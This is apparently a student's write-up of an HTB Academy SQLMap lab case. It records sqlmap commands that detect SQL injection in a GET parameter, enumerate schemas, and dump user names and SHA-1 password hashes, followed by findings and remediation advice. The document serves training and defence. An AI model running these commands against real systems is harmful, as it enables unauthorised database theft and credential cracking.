# HTB Academy -- SQLMap Essentials

## Case #1: SQL Injection Assessment & Database Enumeration

![HTB
Academy](https://img.shields.io/badge/HTB-Academy-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![SQLMap](https://img.shields.io/badge/Tool-SQLMap-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Completed-success?style=for-the-badge)

## Overview

This document contains my practical notes for **Case #1** of the HTB
Academy SQLMap Essentials module.

The exercise involved identifying a SQL injection vulnerability in a web
application's GET parameter, enumerating the database structure,
searching database metadata for a column name, and examining
user-account records.

### Learning objectives

-   Identify SQL injection vulnerabilities using SQLMap.
-   Understand the different SQL injection techniques detected by
    SQLMap.
-   Enumerate database schemas, tables, and columns.
-   Search database metadata for column names.
-   Retrieve selected database records in an authorized lab.
-   Understand password hashes and the risks of weak password-storage
    algorithms.
-   Identify security weaknesses and recommend suitable mitigations.

> **Lab environment:** HTB Academy -- SQLMap Essentials\
> **Case:** Case #1\
> **Target endpoint:** `case1.php?id=1`\
> **Tool:** SQLMap 1.10.12\
> **Operating system:** Kali Linux\
> **Backend DBMS identified:** MySQL / MariaDB\
> **Web server fingerprint reported:** Apache 2.4.38 on Debian 10

------------------------------------------------------------------------

# Case #1 -- SQL Injection Assessment

## 1. Understanding the scenario

The target application accepted a GET parameter named `id`.

Target URL used in the supplied terminal session:

``` text
http://154.57.164.66:39824/case1.php?id=1
```

The parameter was tested to determine whether user-controlled input
could influence the application's SQL query.

The case also required database enumeration and inspection of selected
database metadata and records.

## 2. Initial database schema enumeration

### Initial attempt

The first command did not include a query parameter:

``` bash
sqlmap -u "154.57.164.66:39824" --schema
```

SQLMap returned:

``` text
[CRITICAL] no parameter(s) found for testing in the provided data
```

### Correct command

The target URL was corrected by including the `id` GET parameter:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema
```

### Command explanation

  Option       Explanation
  ------------ ---------------------------------------------------
  `-u`         Specifies the target URL.
  `--schema`   Enumerates database schemas, tables, and columns.

### Result

SQLMap identified the backend DBMS as MySQL (MariaDB fork) and detected
that the `id` parameter was injectable.

The output identified the application database:

``` text
testdb
```

Relevant tables included:

``` text
flag1
users
```

The `users` table contained the following columns:

``` text
name
address
birthday
cc
email
id
occupation
password
phone
```

The `flag1` table contained:

``` text
content
id
```

## 3. SQL injection techniques identified

The supplied SQLMap output reported multiple injection techniques for
the GET parameter `id`.

  -----------------------------------------------------------------------
  Technique                           What it means
  ----------------------------------- -----------------------------------
  Boolean-based blind                 Information can be inferred from
                                      differences between TRUE and FALSE
                                      query responses.

  Error-based                         Database error behaviour can reveal
                                      information from SQL expressions.

  Stacked queries                     Multiple SQL statements may be
                                      processed when the database driver
                                      and query context permit it.

  Time-based blind                    Information can be inferred from
                                      differences in database response
                                      time.

  UNION-based                         Results from another SELECT query
                                      can be combined with the original
                                      query when the column structure is
                                      compatible.
  -----------------------------------------------------------------------

The terminal output identified a UNION query with six columns during the
initial injection testing.

### Why this matters

The presence of several detected SQL injection techniques indicates that
the application did not safely isolate the `id` parameter from SQL query
construction in the tested lab environment.

The issue is not limited to one database lookup. Depending on database
permissions and application behaviour, SQL injection can expose metadata
and records that should not be available to an unauthorised user.

## 4. Finding a column containing `style`

### SQLMap command

The following command searched database metadata for column names
containing the text `style`:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --search -C style
```

### Option explanation

  Option       Explanation
  ------------ --------------------------------------------------
  `-u`         Specifies the target URL.
  `--search`   Searches database metadata for matching objects.
  `-C style`   Specifies the column-name search term.

SQLMap asked whether `style` should be treated as a LIKE pattern or an
exact column name. The default LIKE option was selected.

### Result observed in the terminal

``` text
Database: information_schema
Table: ROUTINES

+-----------------+------------+
| Column          | Type       |
+-----------------+------------+
| PARAMETER_STYLE | varchar(8) |
+-----------------+------------+
```

The column name was successfully identified. SQLMap later displayed a
permission warning when attempting to retrieve entries from that
metadata column.

## 5. Retrieving selected user-account fields

The next command selected the `name` and `password` columns from the
`users` table in `testdb`.

### SQLMap command

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" \
-D testdb -T users -C name,password --dump
```

### Option explanation

  Option               Explanation
  -------------------- ----------------------------------------------
  `-u`                 Specifies the target URL.
  `-D testdb`          Selects the `testdb` database.
  `-T users`           Selects the `users` table.
  `-C name,password`   Selects the `name` and `password` columns.
  `--dump`             Retrieves records from the selected columns.

### Hash identification

SQLMap identified the values in the `password` column as possible
password hashes.

The terminal reported:

``` text
[INFO] recognized possible password hashes in column 'password'
[INFO] using hash method 'sha1_generic_passwd'
```

A dictionary-based recovery process was then started using SQLMap's
default dictionary and common suffix options.

The supplied output showed recovered values associated with user
records. Sensitive credential values are intentionally not reproduced in
this README.

### Security observation

The use of SHA-1 for password storage is a significant security
weakness. SHA-1 is a fast general-purpose hash and is not designed to
resist modern password-cracking attacks.

For password storage, applications should use a dedicated
password-hashing algorithm such as Argon2id, bcrypt, or scrypt, with
appropriate work factors and unique salts.

------------------------------------------------------------------------

# Website Vulnerability Assessment

This section documents the security weaknesses evidenced by the supplied
SQLMap terminal output. It describes the tested lab endpoint, not an
independent assessment of every page or component of the website.

## 1. SQL Injection in the GET `id` parameter

`<badge color="danger">`{=html}Confirmed in supplied lab
output`</badge>`{=html}

**Affected endpoint:**

``` text
/case1.php?id=1
```

**Affected input:** `id` (GET parameter)

**Evidence:**

SQLMap identified the `id` parameter as injectable and reported multiple
techniques:

-   Boolean-based blind SQL injection
-   Error-based SQL injection
-   Stacked queries
-   Time-based blind SQL injection
-   UNION-based SQL injection

**Potential impact:**

-   Unauthorised database queries.
-   Exposure of database names, tables, and column structures.
-   Unauthorised access to records.
-   Exposure of sensitive user information.
-   Possible data modification if the database account has sufficient
    permissions and the injection context allows it.

**Recommended remediation:**

-   Use prepared statements and parameterized queries.
-   Never concatenate untrusted GET parameters directly into SQL
    statements.
-   Validate input according to its expected data type.
-   Use a database account with minimum required permissions.
-   Avoid returning detailed database errors to users.

## 2. Sensitive database metadata exposure

`<badge color="warning">`{=html}Demonstrated in lab
enumeration`</badge>`{=html}

**Affected database metadata:** `information_schema`

**Evidence:**

The schema enumeration and column-search output revealed database
structure, including application tables and metadata in
`information_schema`.

**Potential impact:**

-   Disclosure of database and table names.
-   Exposure of column names and application data structure.
-   Assistance to an attacker in identifying sensitive database fields.

**Recommended remediation:**

-   Fix the underlying SQL injection vulnerability.
-   Restrict database account privileges.
-   Ensure application accounts can access only the database objects
    required for their functions.
-   Avoid exposing database errors and internal metadata through
    application responses.

## 3. Exposure of user-account information

`<badge color="danger">`{=html}Confirmed in supplied lab
output`</badge>`{=html}

**Affected database objects:**

``` text
Database: testdb
Table: users
Columns selected: name, password
```

**Evidence:**

The supplied SQLMap command successfully retrieved records from the
selected `users` columns.

**Potential impact:**

-   Exposure of user identities.
-   Disclosure of password hashes.
-   Increased risk of account compromise if users reuse passwords or
    hashes are weakly protected.

**Recommended remediation:**

-   Prevent SQL injection using parameterized queries.
-   Restrict access to user-account tables.
-   Apply least-privilege database permissions.
-   Monitor unusual database access and query patterns.
-   Avoid exposing sensitive account data to application features that
    do not require it.

## 4. Weak password-storage algorithm

`<badge color="warning">`{=html}Confirmed by SQLMap hash
identification`</badge>`{=html}

**Observed hash method:**

``` text
sha1_generic_passwd
```

**Evidence:**

SQLMap identified the retrieved password values as SHA-1 hashes and
performed a dictionary-based recovery attempt.

**Potential impact:**

-   Weak password hashes can be recovered more easily than hashes
    produced by modern password-hashing algorithms.
-   A database disclosure can therefore lead to further account
    compromise.
-   Password reuse can increase the impact beyond the affected
    application.

**Recommended remediation:**

-   Migrate password storage to Argon2id where supported.
-   Alternatively use bcrypt or scrypt with appropriate parameters.
-   Use a unique salt for every password.
-   Apply rate limiting and multi-factor authentication to user login
    flows.
-   Force password resets where there is evidence of credential
    exposure.

## 5. Database permission and error-handling observations

The supplied terminal output included warnings such as:

``` text
[WARNING] potential permission problems detected ('command denied')
```

It also reported that SQLMap had to fall back from a full UNION
technique to a partial UNION technique in some retrieval operations.

These messages are useful testing observations. They do **not**, by
themselves, prove a separate application vulnerability. They indicate
that some database operations were restricted or that a particular
retrieval method encountered limitations.

**Recommended remediation:**

-   Review database grants and application database-account privileges.
-   Keep database error details out of user-facing responses.
-   Log database errors securely for administrators.
-   Review whether the application account has more privileges than
    necessary.

------------------------------------------------------------------------

# Vulnerability Summary

  --------------------------------------------------------------------------
                    No. Finding            Evidence status  Main risk
  --------------------- ------------------ ---------------- ----------------
                      1 SQL injection in   Confirmed by     Unauthorised SQL
                        GET `id`           SQLMap           queries

                      2 Database metadata  Demonstrated     Disclosure of
                        exposure                            schema
                                                            information

                      3 User-account       Demonstrated     Exposure of
                        information                         account records
                        exposure                            and hashes

                      4 SHA-1 password     Identified by    Weak
                        hashing            SQLMap           password-hash
                                                            protection

                      5 Database           Warning          Requires
                        permission/error   observed; not a  configuration
                        observations       separate         review
                                           confirmed        
                                           vulnerability    
  --------------------------------------------------------------------------

> **Assessment scope:** These findings are based on the supplied
> terminal logs for the tested lab endpoint. They should not be
> interpreted as proof that every page, endpoint, or server component
> has been assessed. No independent source-code review or full
> web-application penetration test was performed.

------------------------------------------------------------------------

# Challenge Questions

The answers are intentionally left blank for completion.

### Question 1

What's the name of the column containing `style` in its name?

**Answer:**

``` text
```

### Question 2

What's the Kimberly user's password?

**Answer:**

``` text
```

------------------------------------------------------------------------

# Important SQLMap Options -- Quick Reference

  Option       Purpose
  ------------ ---------------------------------------------------
  `-u`         Specifies the target URL.
  `--schema`   Enumerates database schemas, tables, and columns.
  `--search`   Searches database metadata.
  `-D`         Selects a database.
  `-T`         Selects a table.
  `-C`         Selects one or more columns.
  `--dump`     Retrieves selected database records.

------------------------------------------------------------------------

# Security Recommendations

The following actions are recommended to address the weaknesses
identified in the lab:

### 1. Use parameterized queries

Keep SQL query structure separate from user-provided values.

Example using PHP PDO:

``` php
$stmt = $pdo->prepare(
    "SELECT * FROM users WHERE id = :id"
);

$stmt->execute([
    'id' => $id
]);
```

### 2. Validate user input

Validate values according to their expected type and format. For dynamic
table names or column names, use a strict allowlist rather than
accepting arbitrary user input.

### 3. Apply least-privilege database access

The web application's database account should only have the permissions
needed for its normal functions.

### 4. Improve password storage

Use Argon2id, bcrypt, or scrypt instead of SHA-1 for password storage.
Configure suitable work factors and unique salts.

### 5. Secure error handling

Do not expose SQL queries, database errors, or internal configuration
details to users.

### 6. Monitor database activity

Monitor unusual query patterns, repeated errors, unexpected access to
system metadata, and large-scale data retrieval.

### 7. Retest after remediation

Repeat authorised security testing after fixes are applied to verify
that the injection points are no longer exploitable.

------------------------------------------------------------------------

# What I Learned

Through this practical exercise, I improved my understanding of:

-   Identifying SQL injection vulnerabilities using SQLMap.
-   Understanding boolean-based, error-based, stacked-query, time-based,
    and UNION-based SQL injection.
-   Enumerating database schemas, tables, and columns.
-   Searching database metadata for column names.
-   Retrieving selected database records in an authorised lab.
-   Understanding SHA-1 password hashes and dictionary-based recovery.
-   Recognising the security impact of database information disclosure.
-   Understanding why least-privilege database permissions are
    important.
-   Applying parameterized queries and modern password hashing to
    prevent common weaknesses.

## Conclusion

Case #1 demonstrated how an injectable web parameter can expose database
metadata and user-account information. It also highlighted the
importance of secure SQL query construction, restricted database
permissions, and modern password-storage algorithms.

**Case #1 -- Practical assessment documented.**

------------------------------------------------------------------------

## References

-   [OWASP SQL Injection Prevention Cheat
    Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
-   [OWASP Query Parameterization Cheat
    Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html)
-   [OWASP Web Security Testing Guide -- SQL
    Injection](https://owasp.org/www-project-web-security-testing-guide/)

------------------------------------------------------------------------

*Disclaimer: This document records activity in an authorised HTB Academy
lab environment. Only conduct security testing on systems for which you
have explicit permission.*
